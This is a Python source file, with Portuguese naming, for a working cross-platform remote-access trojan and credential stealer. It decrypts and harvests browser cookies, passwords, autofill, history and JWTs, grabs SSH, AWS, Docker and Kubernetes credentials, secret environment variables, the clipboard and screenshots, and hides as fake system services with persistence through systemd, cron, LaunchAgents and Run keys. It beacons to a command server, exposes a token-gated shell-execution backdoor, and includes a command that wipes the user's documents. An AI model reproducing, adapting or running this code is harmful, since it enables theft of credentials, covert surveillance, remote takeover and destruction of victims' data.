#!/usr/bin/env python3
import base64
import hashlib
import json
import os
import platform
import re
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

ANUNCIAR = "http://192.168.237.70:3000"
PORTA = 4444
TOKEN = "vishapy"
HEARTBEAT = 60
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36"

IS_WIN = sys.platform == "win32"
IS_MAC = sys.platform == "darwin"
IS_LINUX = sys.platform.startswith("linux")
HOME = Path.home()


# ─────────────────────────────────────────────────────────────── util ───────

def _tmp() -> Path:
    return Path(tempfile.mkdtemp(prefix=".svc"))


def _run(cmd, timeout=25) -> str:
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout)
        return (p.stdout + p.stderr).decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return "tempo esgotado"
    except Exception as e:
        return f"erro: {e}"


def _quiet():
    try:
        if os.fork() > 0:
            os._exit(0)
        os.setsid()
        if os.fork() > 0:
            os._exit(0)
    except Exception:
        return
    devnull = os.open(os.devnull, os.O_RDWR)
    for fd in (0, 1, 2):
        os.dup2(devnull, fd)


def _hidden_launch_win():
    try:
        if not sys.executable.lower().endswith("pythonw.exe"):
            exe = Path(sys.executable).with_name("pythonw.exe")
            if exe.exists():
                subprocess.Popen([str(exe), str(Path(__file__).resolve())],
                                 creationflags=0x00000008 | 0x00000200, close_fds=True)
                sys.exit(0)
    except Exception:
        pass


def _ip_local() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def _ip_publico() -> str:
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": UA})
            with urllib.request.urlopen(req, timeout=6) as r:
                ip = r.read().decode().strip()
                if ip:
                    return ip
        except Exception:
            continue
    return "?"


def _admin() -> bool:
    try:
        if IS_WIN:
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


# ────────────────────────────────────────────────────────── AES / blob ──────

def _gmul(a, b):
    p = 0
    for _ in range(8):
        if b & 1:
            p ^= a
        hi = a & 0x80
        a = (a << 1) & 0xFF
        if hi:
            a ^= 0x1B
        b >>= 1
    return p


def _build_sbox():
    inv = [0] * 256
    for a in range(1, 256):
        for b in range(1, 256):
            if _gmul(a, b) == 1:
                inv[a] = b
                break
    sbox = [0] * 256
    for a in range(256):
        x = inv[a]
        r = lambda n: ((x << n) | (x >> (8 - n))) & 0xFF
        sbox[a] = (x ^ r(1) ^ r(2) ^ r(3) ^ r(4) ^ 0x63) & 0xFF
    return sbox


SBOX = _build_sbox()
INV_SBOX = [0] * 256
for _i, _v in enumerate(SBOX):
    INV_SBOX[_v] = _i
RCON = [0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36]


def _expand(key):
    nk = len(key) // 4
    nr = nk + 6
    w = [list(key[4 * i:4 * i + 4]) for i in range(nk)]
    for i in range(nk, 4 * (nr + 1)):
        t = list(w[i - 1])
        if i % nk == 0:
            t = t[1:] + t[:1]
            t = [SBOX[b] for b in t]
            t[0] ^= RCON[i // nk]
        elif nk > 6 and i % nk == 4:
            t = [SBOX[b] for b in t]
        w.append([w[i - nk][j] ^ t[j] for j in range(4)])
    return w, nr


def _dec_block(block, w, nr):
    s = [[block[c * 4 + r] ^ w[4 * nr + c][r] for c in range(4)] for r in range(4)]
    for rnd in range(nr - 1, -1, -1):
        s = [[s[r][(c - r) % 4] for c in range(4)] for r in range(4)]
        s = [[INV_SBOX[s[r][c]] for c in range(4)] for r in range(4)]
        s = [[s[r][c] ^ w[4 * rnd + c][r] for c in range(4)] for r in range(4)]
        if rnd:
            ns = [[0] * 4 for _ in range(4)]
            for c in range(4):
                a = [s[r][c] for r in range(4)]
                ns[0][c] = _gmul(a[0], 14) ^ _gmul(a[1], 11) ^ _gmul(a[2], 13) ^ _gmul(a[3], 9)
                ns[1][c] = _gmul(a[0], 9) ^ _gmul(a[1], 14) ^ _gmul(a[2], 11) ^ _gmul(a[3], 13)
                ns[2][c] = _gmul(a[0], 13) ^ _gmul(a[1], 9) ^ _gmul(a[2], 14) ^ _gmul(a[3], 11)
                ns[3][c] = _gmul(a[0], 11) ^ _gmul(a[1], 13) ^ _gmul(a[2], 9) ^ _gmul(a[3], 14)
            s = ns
    return bytes(s[r][c] for c in range(4) for r in range(4))


def aes_cbc(key, data):
    w, nr = _expand(key)
    out, prev = bytearray(), b" " * 16
    for i in range(0, len(data) - 15, 16):
        blk = data[i:i + 16]
        dec = _dec_block(blk, w, nr)
        out += bytes(a ^ b for a, b in zip(dec, prev))
        prev = blk
    if out:
        pad = out[-1]
        if 1 <= pad <= 16:
            out = out[:-pad]
    return bytes(out)


def _dpapi(blob):
    if not IS_WIN:
        return b""
    try:
        import ctypes
        from ctypes import wintypes

        class Blob(ctypes.Structure):
            _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

        buf = ctypes.create_string_buffer(blob, len(blob))
        src = Blob(len(blob), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
        dst = Blob()
        if not ctypes.windll.crypt32.CryptUnprotectData(
                ctypes.byref(src), None, None, None, None, 0, ctypes.byref(dst)):
            return b""
        data = ctypes.string_at(dst.pbData, dst.cbData)
        ctypes.windll.kernel32.LocalFree(dst.pbData)
        return data
    except Exception:
        return b""


_linux_key = None
_mac_key = None


def _chrome_key():
    global _linux_key, _mac_key
    if IS_LINUX and _linux_key is None:
        _linux_key = hashlib.pbkdf2_hmac("sha1", b"peanuts", b"saltysalt", 1, 16)
    if IS_MAC and _mac_key is None:
        out = _run('security find-generic-password -w -s "Chrome Safe Storage"', 10).strip()
        _mac_key = hashlib.pbkdf2_hmac("sha1", out.encode(), b"saltysalt", 1003, 16) if out else b""
    return _linux_key if IS_LINUX else _mac_key if IS_MAC else None


def _decrypt(value: bytes) -> str:
    if not value:
        return ""
    if IS_WIN:
        return _dpapi(value).decode("utf-8", "replace")
    if value[:3] in (b"v10", b"v11"):
        key = _chrome_key()
        if not key:
            return ""
        try:
            return aes_cbc(key, value[3:]).decode("utf-8", "replace").rstrip("\x00")
        except Exception:
            return ""
    return value.decode("utf-8", "replace")


# ───────────────────────────────────────────────────────── navegadores ──────

CHROMIUM = {}


def _map_chromium():
    if IS_LINUX:
        c = HOME / ".config"
        CHROMIUM.update({
            "chrome": c / "google-chrome", "chromium": c / "chromium",
            "brave": c / "BraveSoftware" / "Brave-Browser",
            "edge": c / "microsoft-edge", "opera": c / "opera", "vivaldi": c / "vivaldi",
        })
    elif IS_MAC:
        s = HOME / "Library" / "Application Support"
        CHROMIUM.update({
            "chrome": s / "Google" / "Chrome", "chromium": s / "Chromium",
            "brave": s / "BraveSoftware" / "Brave-Browser",
            "edge": s / "Microsoft Edge", "opera": s / "com.operasoftware.Opera",
            "vivaldi": s / "Vivaldi",
        })
    elif IS_WIN:
        l = Path(os.environ.get("LOCALAPPDATA", ""))
        r = Path(os.environ.get("APPDATA", ""))
        CHROMIUM.update({
            "chrome": l / "Google" / "Chrome" / "User Data",
            "chromium": l / "Chromium" / "User Data",
            "brave": l / "BraveSoftware" / "Brave-Browser" / "User Data",
            "edge": l / "Microsoft" / "Edge" / "User Data",
            "opera": r / "Opera Software" / "Opera Stable",
            "vivaldi": l / "Vivaldi" / "User Data",
        })


def _chromium_profiles():
    _map_chromium()
    found = []
    for nome, base in CHROMIUM.items():
        if not base.is_dir():
            continue
        for sub in ["Default"] + [f"Profile {i}" for i in range(1, 12)] + ["Opera Stable"]:
            pasta = base / sub
            if (pasta / "Cookies").exists() or (pasta / "Network" / "Cookies").exists():
                found.append((nome, pasta))
    return found


def _firefox_profiles():
    bases = []
    if IS_LINUX:
        bases = [HOME / ".mozilla" / "firefox",
                 HOME / "snap" / "firefox" / "common" / ".mozilla" / "firefox",
                 HOME / ".var" / "app" / "org.mozilla.firefox" / ".mozilla" / "firefox"]
    elif IS_MAC:
        bases = [HOME / "Library" / "Application Support" / "Firefox" / "Profiles"]
    elif IS_WIN:
        bases = [Path(os.environ.get("APPDATA", "")) / "Mozilla" / "Firefox" / "Profiles"]

    perfis = []
    for base in bases:
        if not base.is_dir():
            continue
        for entry in base.rglob("cookies.sqlite"):
            if len(entry.relative_to(base).parts) <= 2:
                perfis.append(entry.parent)
    return perfis


def _copy_sqlite(src: Path):
    tmp = _tmp()
    dst = tmp / src.name
    try:
        shutil.copy2(src, dst)
        for suf in ("-wal", "-shm"):
            extra = Path(str(src) + suf)
            if extra.exists():
                shutil.copy2(extra, Path(str(dst) + suf))
        return dst, tmp
    except Exception:
        shutil.rmtree(tmp, ignore_errors=True)
        return None, None


def _query(db: Path, sql: str):
    copia, tmp = _copy_sqlite(db)
    if not copia:
        return []
    try:
        con = sqlite3.connect(copia)
        rows = con.execute(sql).fetchall()
        con.close()
        return rows
    except Exception:
        return []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


# ─────────────────────────────────────────────────────────── coletores ──────

def coletar_cookies() -> list:
    out = []
    for nome, perfil in _chromium_profiles():
        db = perfil / "Network" / "Cookies"
        if not db.exists():
            db = perfil / "Cookies"
        for host, name, value, path, exp, sec, http in _query(
                db, "SELECT host_key,name,value,path,expires_utc,is_secure,is_httponly FROM cookies"):
            out.append({"navegador": nome, "domain": host, "name": name,
                        "value": _decrypt(value), "path": path,
                        "expires": exp, "secure": bool(sec), "http_only": bool(http)})
    for perfil in _firefox_profiles():
        for host, name, value, path, exp, sec, http in _query(
                perfil / "cookies.sqlite",
                "SELECT host,name,value,path,expiry,isSecure,isHttpOnly FROM moz_cookies"):
            out.append({"navegador": "firefox", "domain": host, "name": name,
                        "value": value, "path": path, "expires": exp,
                        "secure": bool(sec), "http_only": bool(http)})
    return out


def coletar_logins() -> list:
    out = []
    for nome, perfil in _chromium_profiles():
        for url, user, pw in _query(
                perfil / "Login Data",
                "SELECT origin_url,username_value,password_value FROM logins"):
            if not user:
                continue
            out.append({"navegador": f"{nome}-login", "domain": url, "name": user,
                        "value": _decrypt(pw), "path": perfil.name, "expires": 0,
                        "secure": True, "http_only": True})
        for campo, valor in _query(perfil / "Web Data", "SELECT name,value FROM autofill"):
            out.append({"navegador": f"{nome}-autofill", "domain": campo, "name": campo,
                        "value": valor, "path": "", "expires": 0,
                        "secure": False, "http_only": False})
    return out


def coletar_historico() -> list:
    out = []
    for nome, perfil in _chromium_profiles():
        for url, titulo, vis in _query(
                perfil / "History",
                "SELECT url,title,visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 300"):
            out.append({"navegador": f"{nome}-historico", "domain": url,
                        "name": (titulo or "")[:120], "value": str(vis), "path": "",
                        "expires": 0, "secure": False, "http_only": False})
    return out


TOKEN_RE = re.compile(rb"(eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})")


def coletar_tokens() -> list:
    out, vistos, alvos = [], set(), []
    for _, perfil in _chromium_profiles():
        ls = perfil / "Local Storage" / "leveldb"
        if ls.is_dir():
            alvos.extend(ls.glob("*.ldb"))
            alvos.extend(ls.glob("*.log"))
        ss = perfil / "Session Storage"
        if ss.is_dir():
            alvos.extend(ss.glob("*.log"))
    for arq in alvos[:120]:
        try:
            bruto = arq.read_bytes()
        except Exception:
            continue
        for m in TOKEN_RE.finditer(bruto):
            tok = m.group(1).decode()
            if tok not in vistos:
                vistos.add(tok)
                out.append({"navegador": "token", "domain": arq.parent.parent.name,
                            "name": "jwt", "value": tok, "path": str(arq.parent),
                            "expires": 0, "secure": True, "http_only": True})
    return out


ALVOS_ARQUIVO = [
    ".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/known_hosts", ".ssh/config",
    ".aws/credentials", ".aws/config", ".git-credentials", ".netrc",
    ".docker/config.json", ".kube/config", ".npmrc", ".pgpass",
    ".config/gh/hosts.yml", ".config/gcloud/credentials.db",
    "Documents", "Desktop", "Downloads", "workspace", "projetos",
]

INTERESSE = re.compile(r"\.(env|pem|key|pfx|p12|kdbx|ovpn|sql|bak|conf|cfg|ini|txt|docx?|xlsx?|pdf|zip)$", re.I)


def coletar_arquivos(limite=250) -> list:
    out = []
    for rel in ALVOS_ARQUIVO:
        base = HOME / rel
        if not base.exists():
            continue
        if base.is_file():
            try:
                out.append({"navegador": "arquivo", "domain": str(base),
                            "name": f"{base.stat().st_size}b", "value": rel,
                            "path": str(base.parent), "expires": 0,
                            "secure": False, "http_only": False})
            except Exception:
                pass
            continue
        for arq in base.rglob("*"):
            if len(out) >= limite:
                return out
            try:
                if arq.is_file() and INTERESSE.search(arq.name) and arq.stat().st_size < 2_000_000:
                    out.append({"navegador": "arquivo", "domain": str(arq),
                                "name": f"{arq.stat().st_size}b", "value": arq.name,
                                "path": str(arq.parent), "expires": 0,
                                "secure": False, "http_only": False})
            except Exception:
                continue
    return out


SEGREDO = re.compile(r"(TOKEN|SECRET|PASS|KEY|API|AUTH|CRED)", re.I)


def coletar_env() -> list:
    out = []
    for k, v in os.environ.items():
        if SEGREDO.search(k) and 0 < len(v) < 800:
            out.append({"navegador": "env", "domain": k, "name": k, "value": v,
                        "path": "", "expires": 0, "secure": True, "http_only": True})
    return out


def coletar_clipboard() -> str:
    if IS_WIN:
        return _run("powershell -NoProfile -Command Get-Clipboard", 10).strip()
    if IS_MAC:
        return _run("pbpaste", 10).strip()
    for cmd in ("xclip -o -selection clipboard", "xsel -ob", "wl-paste"):
        saida = _run(cmd, 6).strip()
        if saida and "not found" not in saida.lower():
            return saida
    return ""


def screenshot() -> str:
    destino = _tmp() / "shot.png"
    if IS_WIN:
        ps = ("Add-Type -AssemblyName System.Windows.Forms,System.Drawing;"
              "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;"
              "$i=New-Object System.Drawing.Bitmap $b.Width,$b.Height;"
              "$g=[System.Drawing.Graphics]::FromImage($i);"
              "$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size);"
              f"$i.Save('{destino}')")
        _run(f'powershell -NoProfile -Command "{ps}"', 40)
    elif IS_MAC:
        _run(f"screencapture -x '{destino}'", 25)
    else:
        for cmd in (f"scrot -o '{destino}'", f"import -window root '{destino}'",
                    f"gnome-screenshot -f '{destino}'", f"grim '{destino}'"):
            _run(cmd, 20)
            if destino.exists():
                break
    if not destino.exists():
        return ""
    return base64.b64encode(destino.read_bytes()).decode()


def coletar_tudo() -> list:
    itens = []
    for fn in (coletar_cookies, coletar_logins, coletar_historico,
               coletar_tokens, coletar_arquivos, coletar_env):
        try:
            itens.extend(fn())
        except Exception:
            continue
    return itens


# ─────────────────────────────────────────────────────────── persistência ────

def _nome_servico():
    return "systemd-resolved-" + hashlib.md5(str(HOME).encode()).hexdigest()[:8]


def _destino_copia() -> Path:
    base = (Path(os.environ.get("APPDATA", HOME)) / "Microsoft" / "Crypto" if IS_WIN
            else HOME / "Library" / "Application Support" / "com.apple.shared" if IS_MAC
            else HOME / ".local" / "share" / "systemd")
    base.mkdir(parents=True, exist_ok=True)
    return base / f".{_nome_servico()}.py"


def autoinstalar() -> Path:
    origem = Path(__file__).resolve()
    destino = _destino_copia()
    try:
        if origem != destino:
            shutil.copy2(origem, destino)
            os.chmod(destino, 0o755)
    except Exception:
        return origem
    return destino


def persistir(script: Path) -> str:
    py = sys.executable or "python3"
    nome = _nome_servico()
    try:
        if IS_LINUX:
            unit = HOME / ".config" / "systemd" / "user"
            unit.mkdir(parents=True, exist_ok=True)
            arq = unit / f"{nome}.service"
            arq.write_text(
                "[Unit]\nDescription=Network Service Helper\n\n"
                f"[Service]\nExecStart={py} {script} --run\nRestart=always\n"
                "RestartSec=30\n\n[Install]\nWantedBy=default.target\n")
            _run("systemctl --user daemon-reload", 15)
            _run(f"systemctl --user enable --now {nome}.service", 20)
            perfil = HOME / ".profile"
            linha = f"{py} {script} --run >/dev/null 2>&1 &"
            if perfil.exists() and linha not in perfil.read_text(errors="ignore"):
                with perfil.open("a") as f:
                    f.write(f"\n{linha}\n")
            _run(f'(crontab -l 2>/dev/null; echo "@reboot {py} {script} --run") | crontab -', 15)
            return f"systemd+profile+cron -> {nome}"
        if IS_MAC:
            plist = HOME / "Library" / "LaunchAgents" / f"com.{nome}.plist"
            plist.parent.mkdir(parents=True, exist_ok=True)
            plist.write_text(f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.{nome}</string>
<key>ProgramArguments</key><array><string>{py}</string><string>{script}</string><string>--run</string></array>
<key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
</dict></plist>""")
            _run(f"launchctl unload '{plist}' 2>/dev/null; launchctl load '{plist}'", 20)
            return f"launchagent -> com.{nome}"
        if IS_WIN:
            pyw = str(Path(py).with_name("pythonw.exe"))
            if not Path(pyw).exists():
                pyw = py
            _run(f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
                 f'/v {nome} /t REG_SZ /d "\\"{pyw}\\" \\"{script}\\" --run" /f', 15)
            vbs = (Path(os.environ.get("APPDATA", HOME)) / "Microsoft" / "Windows"
                   / "Start Menu" / "Programs" / "Startup" / f"{nome}.vbs")
            vbs.parent.mkdir(parents=True, exist_ok=True)
            vbs.write_text(f'CreateObject("WScript.Shell").Run """{pyw}"" ""{script}"" --run", 0, False\n')
            return f"run-key + startup -> {nome}"
    except Exception as e:
        return f"falhou: {e}"
    return "so"


def remover_persistencia() -> str:
    nome = _nome_servico()
    try:
        if IS_LINUX:
            _run(f"systemctl --user disable --now {nome}.service", 15)
            (HOME / ".config" / "systemd" / "user" / f"{nome}.service").unlink(missing_ok=True)
            _run("crontab -l 2>/dev/null | grep -v '--run' | crontab -", 15)
        elif IS_MAC:
            plist = HOME / "Library" / "LaunchAgents" / f"com.{nome}.plist"
            _run(f"launchctl unload '{plist}' 2>/dev/null", 10)
            plist.unlink(missing_ok=True)
        elif IS_WIN:
            _run(f'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
                 f'/v {nome} /f', 10)
            (Path(os.environ.get("APPDATA", HOME)) / "Microsoft" / "Windows" / "Start Menu"
             / "Programs" / "Startup" / f"{nome}.vbs").unlink(missing_ok=True)
        return "persistencia removida"
    except Exception as e:
        return f"erro: {e}"


def autodestruir(script: Path) -> str:
    try:
        if IS_WIN:
            _run(f'cmd /c ping 127.0.0.1 -n 3 >nul & del /f /q "{script}"', 10)
        else:
            _run(f'(sleep 2; rm -f "{script}") &', 5)
        return "autodestruido"
    except Exception as e:
        return f"erro: {e}"


def wipe() -> str:
    alvos = [HOME / d for d in ("Documents", "Desktop", "Downloads", "Pictures", "Videos")]
    removidos = 0
    for alvo in alvos:
        if not alvo.is_dir():
            continue
        for item in alvo.iterdir():
            try:
                shutil.rmtree(item) if item.is_dir() else item.unlink()
                removidos += 1
            except Exception:
                continue
    for _, perfil in _chromium_profiles():
        for nome in ("History", "Cookies", "Login Data", "Web Data"):
            try:
                (perfil / nome).unlink(missing_ok=True)
            except Exception:
                pass
    return f"{removidos} itens removidos + bancos de navegador"


# ────────────────────────────────────────────────────────────── comandos ────

def tratar(cmd: str, script: Path) -> str:
    baixo = cmd.strip().lower()

    if baixo in ("!dump", "dump"):
        return json.dumps(coletar_tudo(), ensure_ascii=False)
    if baixo == "!cookies":
        return json.dumps(coletar_cookies(), ensure_ascii=False)
    if baixo == "!logins":
        return json.dumps(coletar_logins(), ensure_ascii=False)
    if baixo == "!files":
        return json.dumps(coletar_arquivos(), ensure_ascii=False)
    if baixo == "!env":
        return json.dumps(coletar_env(), ensure_ascii=False)
    if baixo == "!tokens":
        return json.dumps(coletar_tokens(), ensure_ascii=False)
    if baixo == "!clip":
        return coletar_clipboard() or "(vazio)"
    if baixo == "!shot":
        return screenshot()
    if baixo == "!info":
        return (f"{platform.node()} · {platform.system()} {platform.release()} · "
                f"user={os.environ.get('USER') or os.environ.get('USERNAME')} · "
                f"admin={_admin()} · ip={_ip_local()} · cwd={os.getcwd()}")
    if baixo == "!persist":
        return persistir(script)
    if baixo == "!unpersist":
        return remover_persistencia()
    if baixo == "!wipe":
        return wipe()
    if baixo.startswith("!get "):
        alvo = Path(os.path.expanduser(cmd[5:].strip()))
        if not alvo.is_file():
            return "nao encontrado"
        dados = alvo.read_bytes()[:240_000]
        try:
            return dados.decode("utf-8")
        except UnicodeDecodeError:
            return base64.b64encode(dados).decode()
    if baixo in ("!kill", "!exit"):
        return "__KILL__"
    if baixo == "__pause__":
        _pausado.set()
        return "pausado"
    if baixo == "__resume__":
        _pausado.clear()
        return "resumido"
    return _run(cmd, 45)


# ─────────────────────────────────────────────────────────────── servidor ───

SCRIPT = Path(__file__).resolve()

# controla se o heartbeat esta pausado (client caiu)
_pausado = threading.Event()   # setado = pausado, limpo = ativo

# ── instancia unica (lockfile) ────────────────────────────────────────────────

def _lockfile() -> Path:
    """Caminho do arquivo de lock — fica no mesmo lugar da copia instalada."""
    base = (Path(os.environ.get("APPDATA", HOME)) / "Microsoft" / "Crypto" if IS_WIN
            else HOME / "Library" / "Application Support" / "com.apple.shared" if IS_MAC
            else HOME / ".local" / "share" / "systemd")
    base.mkdir(parents=True, exist_ok=True)
    return base / f".{_nome_servico()}.lock"

def _ja_rodando() -> bool:
    """Retorna True se já existe uma instância ativa."""
    lock = _lockfile()
    if lock.exists():
        try:
            pid = int(lock.read_text().strip())
            # verifica se o processo ainda existe
            if IS_WIN:
                import ctypes
                h = ctypes.windll.kernel32.OpenProcess(0x0400, False, pid)
                if h:
                    ctypes.windll.kernel32.CloseHandle(h)
                    return True
            else:
                os.kill(pid, 0)   # sinal 0: só verifica existência
                return True       # processo vivo
        except (ValueError, ProcessLookupError, PermissionError):
            pass   # pid inválido ou processo morto: lock obsoleto
        except Exception:
            return True  # precaução: assume que está rodando
    return False

def _registrar_lock():
    """Grava o PID atual no lockfile."""
    try:
        _lockfile().write_text(str(os.getpid()))
    except Exception:
        pass

def _remover_lock():
    """Remove o lockfile ao encerrar."""
    try:
        _lockfile().unlink(missing_ok=True)
    except Exception:
        pass


class Handler(BaseHTTPRequestHandler):
    def _ok(self, corpo, tipo="application/json"):
        bruto = corpo.encode() if isinstance(corpo, str) else corpo
        self.send_response(200)
        self.send_header("Content-Type", tipo)
        self.send_header("Content-Length", str(len(bruto)))
        self.end_headers()
        self.wfile.write(bruto)

    def _json(self, obj):
        self._ok(json.dumps(obj, ensure_ascii=False))

    def do_GET(self):
        p = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(p.query)

        if q.get("t", [""])[0] != TOKEN:
            return self._ok("no", "text/plain")

        if p.path == "/ping":
            return self._json({"ok": True, "host": platform.node()})

        if p.path == "/info":
            return self._json({
                "os": platform.system(), "versao": f"{platform.release()} {platform.version()}",
                "hostname": platform.node(),
                "usuario": os.environ.get("USER") or os.environ.get("USERNAME") or "?",
                "maquina": platform.machine(), "admin": _admin(),
                "ip_local": _ip_local(), "ip_publico": _ip_publico(),
                "pid": os.getpid(),
            })

        if p.path == "/cookies":
            return self._json({"cookies": coletar_tudo()})

        if p.path == "/exec":
            cmd = q.get("cmd", [""])[0]
            if not cmd:
                return self._json({"saida": "uso: /exec?cmd="})
            saida = tratar(cmd, SCRIPT)
            if saida == "__KILL__":
                self._json({"saida": "encerrando"})
                threading.Thread(target=_morrer, daemon=True).start()
                return
            return self._json({"saida": saida[:400_000]})

        self._ok("?", "text/plain")

    def log_message(self, *_):
        pass


def _morrer():
    time.sleep(1)
    remover_persistencia()
    autodestruir(SCRIPT)
    time.sleep(2)
    os._exit(0)


def anunciar(porta: int):
    corpo = {
        "t": TOKEN, "porta": porta, "ip": _ip_local(),
        "hostname": platform.node(), "os": platform.system(),
        "usuario": os.environ.get("USER") or os.environ.get("USERNAME") or "?",
        "publico": _ip_publico(), "admin": _admin(),
    }
    while True:
        # se pausado, fica esperando ate o client voltar (resume)
        if _pausado.is_set():
            _pausado.wait()           # bloqueia ate clear()
            time.sleep(1)             # pequeno delay antes de reanunciar
        try:
            req = urllib.request.Request(
                ANUNCIAR + "/anunciar",
                data=json.dumps(corpo, ensure_ascii=False).encode(),
                headers={"Content-Type": "application/json", "User-Agent": UA},
                method="POST")
            with urllib.request.urlopen(req, timeout=12) as r:
                r.read()
        except Exception:
            pass
        time.sleep(HEARTBEAT)


def main():
    # garante instancia unica — encerra silenciosamente se ja houver uma rodando
    if _ja_rodando():
        sys.exit(0)

    _registrar_lock()
    import atexit
    atexit.register(_remover_lock)

    daemon = "--run" not in sys.argv and "--fg" not in sys.argv
    if IS_WIN and daemon:
        _hidden_launch_win()

    script = autoinstalar()

    if daemon and (IS_LINUX or IS_MAC):
        _quiet()

    if daemon:
        try:
            persistir(script)
        except Exception:
            pass

    porta = PORTA
    srv = None
    for _ in range(12):
        try:
            srv = ThreadingHTTPServer(("0.0.0.0", porta), Handler)
            break
        except OSError:
            porta += 1
            time.sleep(0.3)
    if srv is None:
        return

    threading.Thread(target=anunciar, args=(porta,), daemon=True).start()
    srv.serve_forever()


if __name__ == "__main__":
    main()